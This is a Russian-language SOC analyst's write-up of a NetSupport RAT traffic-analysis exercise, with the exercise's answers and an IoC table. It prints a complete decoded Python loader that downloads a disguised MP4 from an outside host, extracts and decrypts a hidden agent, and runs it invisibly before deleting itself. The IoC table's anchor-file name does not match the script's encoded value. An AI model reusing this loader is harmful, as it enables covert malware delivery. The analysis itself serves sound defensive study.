
Работая аналитиком в центре оперативного управления безопасностью (SOC) компании, занимающейся азартными играми на тему Дня благодарения, вы видите оповещения о NetSupport RAT на `93.152.209[.]36:443` . Вопреки всем ожиданиям, вы не рассчитывали увидеть эти оповещения. Но вот они!

Для анализа активности и проверки оповещений необходимо получить файл захвата пакетов (pcap) с соответствующего хоста Windows.

Характеристики данной среды следующие:

- Диапазон сегментов локальной сети:  `10.11.10.0/24   ( от 10.11.10.0 до 10.11.10.255 )`
- Домен: `theluckyturkey.com`
- Название среды Active Directory:  `THELUCKYTURKEY`
- Контроллер домена Active Directory (AD):  `10.11.10.10` - LUCKYTURKEY-DC
- Шлюз сегмента локальной сети:  `10.11.10.1`
- Широковещательный адрес сегмента локальной сети:  `10.11.10.255`

Начнем с поиска ip адреса `93.152.209[.]36:443`. 
![Pasted image 20261202214607](Image/Pasted%20image%2020261202214607.png)
Время первого заражения `2026-11-10 18:21:49 UTC`.
Дата и время начала трафика NetSupport RAT `2026-11-10 18:22:07 UTC`.![Pasted image 20261203102232](Image/Pasted%20image%2020261203102232.png)
Физический мак адрес зараженного: `00:12:f0:e5:17:43` отправляет на `00:03:31:c4:58:2d`.
Далее находим по kerberos имя зараженного `desktop-5omvi3l$`
![Pasted image 20261202213922](Image/Pasted%20image%2020261202213922.png)
Имя зараженного `edward.winslow`![Pasted image 20261202214741](Image/Pasted%20image%2020261202214741.png)
Как понять причину?  Пойдем от события `24672` наверх.
![Pasted image 20261202215916](Image/Pasted%20image%2020261202215916.png)
Смотрим по каким ссылкам переходила жертва. Http и dns.
`Событие 11072:` Запрос непонятного домена.
`Событие 11078:` переход на неизвестный сайт.
`Событие 19855-24634:` Загрузка полезной нагрузки под видом MP4
`Событие 24668:` Вредонос делает запрос к неизвестному домену dasiiiitt.com
`/fakeurl.htm` — это жёстко заданный путь (URI) обратного вызова командного сервера (C2), который использует вредоносное ПО удалённого доступа NetSupport RAT

В рамках этого упражнения ответьте на следующие вопросы для вашего отчета об инциденте:

- Каковы дата и время начала трафика NetSupport RAT?
- Какой IP-адрес у зараженного клиента Windows?
- Какой MAC-адрес у зараженного клиента Windows?
- Какое имя хоста у зараженного клиента Windows?
- Какое имя у учетной записи пользователя на зараженном клиенте Windows?

Ответы: 
1. 2026-11-10 18:22:07 UTC
2. 10.11.10.147
3. 00:12:f0:e5:17:43
4. DESKTOP-5OMVI3L
5. edward.winslow

Основные данные по инциденту определены верно. Сначала я предположил, что заражение началось со скачивания файла `5555.mp4`. Но при более детальном разборе трафика выяснилось, что это уже промежуточный этап: перед загрузкой видео хост сам обратился к серверу `96.62.224[.]200` и начал скачивать Python, а значит, система была взломана раньше.

Далее анализ:![Pasted image 20261203092838](Image/Pasted%20image%2020261203092838.png)

Чтобы найти реальную точку входа, я изучил трафик до этого момента. В пакете `11078` нашелся переход на сайт с поддельной капчей, через который пользователь сам запустил вредоносный PowerShell-скрипт. Ниже — разбор этого скрипта после снятия обфускации.
До:
```
'IyAtKi0gY29kaW5nOiB1dGYtOCAtKi0KaW1wb3J0IGJhc2U2NCxnemlwLG9zLHN0cnVjdCxzdWJwcm9jZXNzLHN5cyx0ZW1wZmlsZSxzc2wsdXJsbGliLnJlcXVlc3QKX0NIX1VSTD0iaHR0cDovLzk2LjYyLjIyNC4yMDAvNTU1NS5tcDQiCl9DSF9VVUlEPWJ5dGVzKFs0LDIwNyw2NSwxOTQsMTIsMjM1LDcyLDI0NywxNjksMTY0LDgyLDI0MiwxMDUsMjAxLDE4OSwxMDddKQpfQ0hfTUFHSUM9Ynl0ZXMoWzI2LDI5LDI1MCwwXSkKX0NIX0RBVEFfRElSPSIudjE2YzkzNmViNWFlIgpfQ0hfQU5DSE9SX0I2ND0iTG1Ob1gyUTFPRFUxWWpJd09HSXhNZz09IgpfRU1CRURfVEFHPSIzMTIiCl9FTUJFRF9BTUQ2ND0iaHR0cHM6Ly93d3cucHl0aG9uLm9yZy9mdHAvcHl0aG9uLzMuMTIuNy9weXRob24tMy4xMi43LWVtYmVkLWFtZDY0LnppcCIKX0VNQkVEX1dJTjMyPSJodHRwczovL3d3dy5weXRob24ub3JnL2Z0cC9weXRob24vMy4xMi43L3B5dGhvbi0zLjEyLjctZW1iZWQtd2luMzIuemlwIgpkZWYgX2NoX2RsKHVybCk6CiAgICBpZiBub3QgdXJsLmxvd2VyKCkuc3RhcnRzd2l0aCgiaHR0cCIpOgogICAgICAgIHVybD0iaHR0cDovLyIrdXJsLmxzdHJpcCgiLyIpCiAgICBjdHg9c3NsLmNyZWF0ZV9kZWZhdWx0X2NvbnRleHQoKQogICAgcmVxPXVybGxpYi5yZXF1ZXN0LlJlcXVlc3QodXJsLGhlYWRlcnM9eyJVc2VyLUFnZW50IjoiTW96aWxsYS81LjAifSkKICAgIHdpdGggdXJsbGliLnJlcXVlc3QudXJsb3BlbihyZXEsY29udGV4dD1jdHgsdGltZW91dD0xMjApIGFzIHI6CiAgICAgICAgcmV0dXJuIHIucmVhZCgpCmRlZiBfY2hfcmVhZF9pbnQoYixvKToKICAgIHJldHVybiAoKGJbb10mMjU1KTw8MjQpfCgoYltvKzFdJjI1NSk8PDE2KXwoKGJbbysyXSYyNTUpPDw4KXwoYltvKzNdJjI1NSkKZGVmIF9jaF9kZWNyeXB0X2Jsb2IoYmxvYik6CiAgICBmb3IgaSBpbiByYW5nZShsZW4oX0NIX01BR0lDKSk6CiAgICAgICAgaWYgYmxvYltpXSE9X0NIX01BR0lDW2ldOgogICAgICAgICAgICByYWlzZSBWYWx1ZUVycm9yKCJiYWQgYmxvYiIpCiAgICBrZXlfbGVuPShibG9iWzRdPDw4KXxibG9iWzVdCiAgICBvPTYKICAgIGtleT1ibG9iW286bytrZXlfbGVuXTsgbys9a2V5X2xlbgogICAgZGF0YV9sZW49X2NoX3JlYWRfaW50KGJsb2Isbyk7IG8rPTQKICAgIGVuYz1ieXRlYXJyYXkoYmxvYltvOm8rZGF0YV9sZW5dKQogICAgZm9yIGkgaW4gcmFuZ2UobGVuKGVuYykpOgogICAgICAgIGVuY1tpXV49a2V5W2klbGVuKGtleSldCiAgICByZXR1cm4gZ3ppcC5kZWNvbXByZXNzKGJ5dGVzKGVuYykpLmRlY29kZSgidXRmLTgiKQpkZWYgX2NoX2ZpbmRfdXVpZF9ib3goZGF0YSwgdWlkKToKICAgIGk9MAogICAgbj1sZW4oZGF0YSkKICAgIHdoaWxlIGkrODw9bjoKICAgICAgICBzaXplPV9jaF9yZWFkX2ludChkYXRhLGkpCiAgICAgICAgaWYgc2l6ZTwyNCBvciBpK3NpemU+bjoKICAgICAgICAgICAgaSs9MQogICAgICAgICAgICBjb250aW51ZQogICAgICAgIGlmIGRhdGFbaSs0OmkrOF09PWIidXVpZCIgYW5kIGRhdGFbaSs4OmkrMjRdPT11aWQ6CiAgICAgICAgICAgIHJldHVybiBkYXRhW2krMjQ6aStzaXplXQogICAgICAgIGlmIHNpemU8ODoKICAgICAgICAgICAgaSs9MQogICAgICAgICAgICBjb250aW51ZQogICAgICAgIGkrPXNpemUKICAgIHJhaXNlIFZhbHVlRXJyb3IoInV1aWQgYm94IG1pc3NpbmciKQpkZWYgX2NoX2Zyb21fY2FycmllcihyYXcpOgogICAgcmV0dXJuIF9jaF9kZWNyeXB0X2Jsb2IoX2NoX2ZpbmRfdXVpZF9ib3gocmF3LF9DSF9VVUlEKSkKZGVmIF9jaF9lbWJlZF9yb290KCk6CiAgICByZXR1cm4gb3MucGF0aC5qb2luKG9zLmVudmlyb24uZ2V0KCJMT0NBTEFQUERBVEEiLCIiKSxfQ0hfREFUQV9ESVIsInB5LWVtYmVkIixfRU1CRURfVEFHKQpkZWYgX2NoX2Vuc3VyZV9weXRob24oKToKICAgIGV4ZT1zeXMuZXhlY3V0YWJsZQogICAgaWYgZXhlIGFuZCBvcy5wYXRoLmlzZmlsZShleGUpOgogICAgICAgIHJldHVybiBleGUsWyItWCIsInV0ZjgiXQogICAgcm9vdD1fY2hfZW1iZWRfcm9vdCgpCiAgICBwbGFpbj1vcy5wYXRoLmpvaW4ocm9vdCwicHl0aG9uLmV4ZSIpCiAgICBpZiBvcy5wYXRoLmlzZmlsZShwbGFpbik6CiAgICAgICAgcmV0dXJuIHBsYWluLFsiLVgiLCJ1dGY4Il0KICAgIG9zLm1ha2VkaXJzKHJvb3QsZXhpc3Rfb2s9VHJ1ZSkKICAgIHVybD1fRU1CRURfQU1ENjQgaWYgc3lzLm1heHNpemU+MioqMzIgZWxzZSBfRU1CRURfV0lOMzIKICAgIHpwYXRoPW9zLnBhdGguam9pbih0ZW1wZmlsZS5nZXR0ZW1wZGlyKCksImNoX3B5XyIrb3MudXJhbmRvbSg4KS5oZXgoKSsiLnppcCIpCiAgICB3aXRoIG9wZW4oenBhdGgsIndiIikgYXMgZjoKICAgICAgICBmLndyaXRlKF9jaF9kbCh1cmwpKQogICAgaW1wb3J0IHppcGZpbGUKICAgIHdpdGggemlwZmlsZS5aaXBGaWxlKHpwYXRoKSBhcyB6ZjoKICAgICAgICB6Zi5leHRyYWN0YWxsKHJvb3QpCiAgICB0cnk6CiAgICAgICAgb3MucmVtb3ZlKHpwYXRoKQogICAgZXhjZXB0IE9TRXJyb3I6CiAgICAgICAgcGFzcwogICAgaWYgb3MucGF0aC5pc2ZpbGUocGxhaW4pOgogICAgICAgIHJldHVybiBwbGFpbixbIi1YIiwidXRmOCJdCiAgICByYWlzZSBTeXN0ZW1FeGl0KDEpCmRlZiBfY2hfc2V0X2FuY2hvcigpOgogICAgaWYgbm90IF9DSF9BTkNIT1JfQjY0OgogICAgICAgIHJldHVybgogICAgdHJ5OgogICAgICAgIGltcG9ydCB3aW5yZWcKICAgIGV4Y2VwdCBJbXBvcnRFcnJvcjoKICAgICAgICByZXR1cm4KICAgIG5hbWU9YmFzZTY0LmI2NGRlY29kZShfQ0hfQU5DSE9SX0I2NCkuZGVjb2RlKCJ1dGYtOCIpCiAgICBiYXNlPW9zLmVudmlyb24uZ2V0KCJQcm9ncmFtRGF0YSIsIiIpCiAgICBpZiBub3QgYmFzZToKICAgICAgICByZXR1cm4KICAgIHBhdGg9b3MucGF0aC5qb2luKGJhc2UsbmFtZSkKICAgIHRyeToKICAgICAgICBvcy5tYWtlZGlycyhiYXNlLGV4aXN0X29rPVRydWUpCiAgICAgICAgd2l0aCBvcGVuKHBhdGgsIndiIikgYXMgZjoKICAgICAgICAgICAgZi53cml0ZShiIiIpCiAgICBleGNlcHQgT1NFcnJvcjoKICAgICAgICBwYXNzCmRlZiBfY2hfbWFpbigpOgogICAgcmF3PV9jaF9kbChfQ0hfVVJMKQogICAgYWdlbnRfc3JjPV9jaF9mcm9tX2NhcnJpZXIocmF3KQogICAgYWdlbnRfcGF0aD1vcy5wYXRoLmpvaW4odGVtcGZpbGUuZ2V0dGVtcGRpcigpLCJjaGtfIitvcy51cmFuZG9tKDgpLmhleCgpKyIucHkiKQogICAgd2l0aCBvcGVuKGFnZW50X3BhdGgsInciLGVuY29kaW5nPSJ1dGYtOCIpIGFzIGY6CiAgICAgICAgZi53cml0ZShhZ2VudF9zcmMpCiAgICBweSxhcmdzPV9jaF9lbnN1cmVfcHl0aG9uKCkKICAgIHNpPXN1YnByb2Nlc3MuU1RBUlRVUElORk8oKQogICAgc2kuZHdGbGFnc3w9c3VicHJvY2Vzcy5TVEFSVEZfVVNFU0hPV1dJTkRPVwogICAgc2kud1Nob3dXaW5kb3c9MAogICAgY2Y9MHgwODAwMDAwMAogICAgc3VicHJvY2Vzcy5Qb3BlbihbcHldK2FyZ3MrW2FnZW50X3BhdGhdLHN0YXJ0dXBpbmZvPXNpLGNyZWF0aW9uZmxhZ3M9Y2YpCiAgICBfY2hfc2V0X2FuY2hvcigpCiAgICB0cnk6CiAgICAgICAgb3MucmVtb3ZlKF9fZmlsZV9fKQogICAgZXhjZXB0IE9TRXJyb3I6CiAgICAgICAgcGFzcwppZiBfX25hbWVfXz09Il9fbWFpbl9fIjoKICAgIF9jaF9tYWluKCkK'
```
После:
```
# -*- coding: utf-8 -*-
import base64,gzip,os,struct,subprocess,sys,tempfile,ssl,urllib.request
_CH_URL="http://96.62.224.200/5555.mp4"
_CH_UUID=bytes([4,207,65,194,12,235,72,247,169,164,82,242,105,201,189,107])
_CH_MAGIC=bytes([26,29,250,0])
_CH_DATA_DIR=".v16c936eb5ae"
_CH_ANCHOR_B64="LmNoX2Q1ODU1YjIwOGIxMg=="
_EMBED_TAG="312"
_EMBED_AMD64="https://www.python.org/ftp/python/3.12.7/python-3.12.7-embed-amd64.zip"
_EMBED_WIN32="https://www.python.org/ftp/python/3.12.7/python-3.12.7-embed-win32.zip"
def _ch_dl(url):
    if not url.lower().startswith("http"):
        url="http://"+url.lstrip("/")
    ctx=ssl.create_default_context()
    req=urllib.request.Request(url,headers={"User-Agent":"Mozilla/5.0"})
    with urllib.request.urlopen(req,context=ctx,timeout=120) as r:
        return r.read()
def _ch_read_int(b,o):
    return ((b[o]&255)<<24)|((b[o+1]&255)<<16)|((b[o+2]&255)<<8)|(b[o+3]&255)
def _ch_decrypt_blob(blob):
    for i in range(len(_CH_MAGIC)):
        if blob[i]!=_CH_MAGIC[i]:
            raise ValueError("bad blob")
    key_len=(blob[4]<<8)|blob[5]
    o=6
    key=blob[o:o+key_len]; o+=key_len
    data_len=_ch_read_int(blob,o); o+=4
    enc=bytearray(blob[o:o+data_len])
    for i in range(len(enc)):
        enc[i]^=key[i%len(key)]
    return gzip.decompress(bytes(enc)).decode("utf-8")
def _ch_find_uuid_box(data, uid):
    i=0
    n=len(data)
    while i+8<=n:
        size=_ch_read_int(data,i)
        if size<24 or i+size>n:
            i+=1
            continue
        if data[i+4:i+8]==b"uuid" and data[i+8:i+24]==uid:
            return data[i+24:i+size]
        if size<8:
            i+=1
            continue
        i+=size
    raise ValueError("uuid box missing")
def _ch_from_carrier(raw):
    return _ch_decrypt_blob(_ch_find_uuid_box(raw,_CH_UUID))
def _ch_embed_root():
    return os.path.join(os.environ.get("LOCALAPPDATA",""),_CH_DATA_DIR,"py-embed",_EMBED_TAG)
def _ch_ensure_python():
    exe=sys.executable
    if exe and os.path.isfile(exe):
        return exe,["-X","utf8"]
    root=_ch_embed_root()
    plain=os.path.join(root,"python.exe")
    if os.path.isfile(plain):
        return plain,["-X","utf8"]
    os.makedirs(root,exist_ok=True)
    url=_EMBED_AMD64 if sys.maxsize>2**32 else _EMBED_WIN32
    zpath=os.path.join(tempfile.gettempdir(),"ch_py_"+os.urandom(8).hex()+".zip")
    with open(zpath,"wb") as f:
        f.write(_ch_dl(url))
    import zipfile
    with zipfile.ZipFile(zpath) as zf:
        zf.extractall(root)
    try:
        os.remove(zpath)
    except OSError:
        pass
    if os.path.isfile(plain):
        return plain,["-X","utf8"]
    raise SystemExit(1)
def _ch_set_anchor():
    if not _CH_ANCHOR_B64:
        return
    try:
        import winreg
    except ImportError:
        return
    name=base64.b64decode(_CH_ANCHOR_B64).decode("utf-8")
    base=os.environ.get("ProgramData","")
    if not base:
        return
    path=os.path.join(base,name)
    try:
        os.makedirs(base,exist_ok=True)
        with open(path,"wb") as f:
            f.write(b"")
    except OSError:
        pass
def _ch_main():
    raw=_ch_dl(_CH_URL)
    agent_src=_ch_from_carrier(raw)
    agent_path=os.path.join(tempfile.gettempdir(),"chk_"+os.urandom(8).hex()+".py")
    with open(agent_path,"w",encoding="utf-8") as f:
        f.write(agent_src)
    py,args=_ch_ensure_python()
    si=subprocess.STARTUPINFO()
    si.dwFlags|=subprocess.STARTF_USESHOWWINDOW
    si.wShowWindow=0
    cf=0x08000000
    subprocess.Popen([py]+args+[agent_path],startupinfo=si,creationflags=cf)
    _ch_set_anchor()
    try:
        os.remove(__file__)
    except OSError:
        pass
if __name__=="__main__":
    _ch_main()
```

Как раз тут видно логику. Код начинает выполнение с того, что скачивает файл `5555.mp4`, после чего уже этот самый код начинает обрабатывать файл, в котором находятся  специальный метаданный блок (`uuid` box) с зашифрованным кодом, расшифровывает его и запускает. 
Именно расшифрованный из видео скрипт отвечает за скачивание и запуск самого NetSupport RAT.
Если открыть файл в плеере или загрузить на антивирус, он покажет обычное видео, поэтому антивирусы его пропускают.

То есть пользователь заходит на сайт с фейковой проверкой («капчей»), запускает оттуда скрытый PowerShell-загрузчик, который ставит Python, скачивает обычное с виду видео `5555.mp4`, вытаскивает из его метаданных зашифрованный код и запускает троян удаленного доступа NetSupport RAT.
### Индикаторы компрометации (IoC)

| Категория             | Индикатор                                    | Контекст / Описание                                              |
| :-------------------- | :------------------------------------------- | :--------------------------------------------------------------- |
| **Заражённый хост**   | `10.11.10.147` (`00:12:f0:e5:17:43`)         | Рабочая станция `DESKTOP-5OMVI3L`, пользователь `edward.winslow` |
| **Вредоносный IP**    | `96.62.224[.]200`                            | Сервер первичного обращения и раздачи пейлоада                   |
| **C2-сервер**         | `93.152.209[.]36:443`                        | Управляющий сервер NetSupport RAT                                |
| **Вредоносный домен** | `dasiiiitt[.]com`                            | Домен, резолвящийся в C2-адрес `93.152.209[.]36`                 |
| **URL (доставка)**    | `hxxp://96.62.224[.]200/5555.mp4`            | Ссылка для загрузки видеоконтейнера с зашифрованным агентом      |
| **URL (C2)**          | `hxxp://93.152.209[.]36/fakeurl.htm`         | Жёстко заданный URI обратного вызова NetSupport RAT              |
| **Артефакты (файлы)** | `%LOCALAPPDATA%\.v16c936eb5ae\py-embed\312\` | Скрытая директория с загружаемым интерпретатором Python          |
| **Артефакты (файлы)** | `%ProgramData%\.ch_d1855b208b12`             | Файл-якорь (декодировано из Base64 `_CH_ANCHOR_B64`)             |

